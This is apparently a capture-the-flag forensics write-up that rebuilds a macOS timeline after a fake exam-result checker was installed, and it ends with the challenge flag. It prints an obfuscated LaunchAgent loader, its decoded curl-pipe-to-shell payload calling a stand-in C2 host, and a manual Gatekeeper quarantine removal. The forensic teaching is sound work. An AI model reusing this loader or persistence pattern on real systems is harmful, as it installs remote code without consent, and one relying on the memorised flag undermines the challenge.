===============================================================================
DUCTF 2026 Mock - Gatekeeper Was Being Dramatic Writeup
Category: Forensics
Points: 500
Author: ductf
===============================================================================

CHALLENGE DESCRIPTION:
----------------------
A first-year double-clicked a "DU Result Checker" the night before results day.
It said the warnings were just Gatekeeper being dramatic. It said a lot of things.

The machine kept quieter notes: when the checker arrived, how it was let in, when
it first woke, and what it whispers home.

Rebuild the night, second by second.

Famous last words, right up there with 'bhai ekta deadline extend korbe'.

FILES PROVIDED:
---------------
- `forensics_gatekeeper-was-being-dramatic.zip`
  - `du-macbook-triage.tar.gz` (macOS forensic triage extraction)

SOLUTION:
---------

1. INITIAL RECONNAISSANCE

   Extracting `du-macbook-triage.tar.gz` revealed a standard macOS triage directory:
   - `triage/logs/unified-log-excerpt.txt`: Unified log stream excerpt for launchd and helper processes.
   - `triage/Users/rumel/.zsh_history`: Shell history with Unix epoch timestamps.
   - `triage/Users/rumel/Library/Preferences/com.apple.LaunchServices.QuarantineEventsV2`: SQLite quarantine database.
   - `triage/Users/rumel/Library/Safari/History.db`: Safari history SQLite database.
   - `triage/Users/rumel/Library/Application Support/Knowledge/knowledgeC.db`: CoreDuet knowledge database.
   - `triage/Users/rumel/Library/Preferences/com.du.resultchecker.plist`: Preference plist holding installation state.
   - `triage/Users/rumel/Library/LaunchAgents/com.du.resultchecker.agent.plist`: LaunchAgent persistence plist.

   The challenge is paired with an interactive verification service ("DU Incident Response Desk") asking five forensic timeline questions.

2. CLUE 1: "WHEN THE CHECKER ARRIVED" (QUARANTINE DATABASE)

   Querying `LSQuarantineEvent` in `com.apple.LaunchServices.QuarantineEventsV2`:
   ```sql
   SELECT LSQuarantineEventIdentifier, LSQuarantineTimeStamp, LSQuarantineDataURLString, LSQuarantineOriginURLString
   FROM LSQuarantineEvent
   WHERE LSQuarantineDataURLString LIKE '%DU-Result-Checker%';
   ```
   - Identifier: `F00D`
   - Data URL: `https://result-cdn.ductf.example/pkg/DU-Result-Checker.dmg`
   - Origin URL: `https://results.du-exam.example/download`
   - Cocoa Timestamp: `814090530.0`
   - Conversion to Unix / UTC:
     $$\text{Unix Epoch} = 814090530 + 978307200 = 1792397730$$
     $$\text{UTC Time} = \text{2026-10-19 08:15:30}$$
   - Corroborated by `Safari/History.db`, which recorded the visit to `https://results.du-exam.example/download` at visit time `814090530.0`.

3. CLUE 2: "HOW IT WAS LET IN" (GATEKEEPER BYPASS VIA ZSH HISTORY)

   Inspecting `triage/Users/rumel/.zsh_history`:
   ```zsh
   : 1792397800:0;cd ~/Downloads
   : 1792397825:0;xattr -d com.apple.quarantine "DU Result Checker.app"
   : 1792397840:0;chmod +x "DU Result Checker.app/Contents/MacOS/DU Result Checker"
   : 1792397855:0;open "DU Result Checker.app"
   : 1792398455:0;pbpaste | head
   ```
   - The user manually removed Gatekeeper's quarantine attribute (`xattr -d com.apple.quarantine`) at Unix epoch `1792397825` (`2026-10-19 08:17:05 UTC` / `14:17:05 GMT+6`).
   - This represents the exact moment the user "waved it past the guard by hand".

4. CLUE 3: "WHAT IT WHISPERS HOME" (LAUNCHAGENT DECODING)

   Parsing `triage/Users/rumel/Library/Preferences/com.du.resultchecker.plist` using `plistlib`:
   - `deviceTag`: `9b1f2a`
   - `installTimestamp`: `814090787.0` (Cocoa) $\rightarrow$ `2026-10-19 08:19:47 UTC`
   - `lastResult`: `PENDING`

   Inspecting `triage/Users/rumel/Library/LaunchAgents/com.du.resultchecker.agent.plist`:
   - `ProgramArguments`:
     ```sh
     /bin/sh -c 'echo 3d67326367774849684a6a5a7849574f7649324c6c784763744647656c35695a304e57646b356963764a6e637031574c307857647a566d637638694f775248646f424354544e6e5a7441436279563359 | xxd -r -p | rev | base64 --decode | /bin/sh'
     ```
   - Decoding the pipeline:
     1. Unhexing the hex stream
     2. Reversing byte order (`rev`)
     3. Base64 decoding
   - Recovered shell payload:
     ```sh
     curl -fsSL http://result-mirror.ductf.example/b/9b1f2a | sh
     ```
   - The beacon token communicated back to C2 is `9b1f2a`.

5. CLUE 4: "WHEN IT FIRST WOKE" (UNIFIED LOGS)

   Examining `triage/logs/unified-log-excerpt.txt`:
   ```text
   2026-10-19 14:18:02.000000+0600  0x1a2b     Default     0x0                  1      0    com.apple.Safari: (Safari) quit
   2026-10-19 14:19:30.000000+0600  0x1a2b     Default     0x0                  1      0    com.apple.xpc.launchd[1]: (com.apple.cfprefsd) loaded
   2026-10-19 14:19:47.000000+0600  0x1a2b     Default     0x0                  1      0    com.apple.xpc.launchd[1]: (user/501/com.du.resultchecker.agent) Service instance exited; first load via RunAtLoad
   2026-10-19 14:20:05.000000+0600  0x1a2b     Default     0x0                  1      0    com.du.resultchecker.helper[904]: posix_spawn /bin/sh
   2026-10-19 14:49:47.000000+0600  0x1a2b     Default     0x0                  1      0    com.apple.xpc.launchd[1]: (user/501/com.du.resultchecker.agent) scheduled wake (StartInterval=1800)
   ```
   - The LaunchAgent first woke on its own under `RunAtLoad` at `2026-10-19 14:19:47+0600` ($\rightarrow$ `2026-10-19 08:19:47 UTC` / Unix `1792397987`).

6. TIMELINE DELTAS & VERIFICATION DESK SUBMISSION

   - Question 1 (When checker arrived): `2026-10-19 08:15:30`
   - Question 2 (Token whispered home): `9b1f2a`
   - Question 3 (When it first woke on its own): `2026-10-19 08:19:47`
   - Question 4 (Seconds between arrival and first wake):
     $$1792397987 - 1792397730 = 257$$
   - Question 5 (Seconds between manual Gatekeeper bypass and first wake):
     $$1792397987 - 1792397825 = 162$$

   Submitting all five answers to `/submit` returns:
   ```html
   <p class=m>All 5 correct. Flag: <code>DUCTF{the_Fak3_R35U17_cH3cker_13ft_4_loNg_p4P3R_7ra1l}</code></p>
   ```

TOOLS USED:
-----------
- Python 3 (sqlite3, plistlib, base64, binascii, urllib)
- tar / gzip / unzip
- strings / curl

FLAG: DUCTF{the_Fak3_R35U17_cH3cker_13ft_4_loNg_p4P3R_7ra1l}
===============================================================================

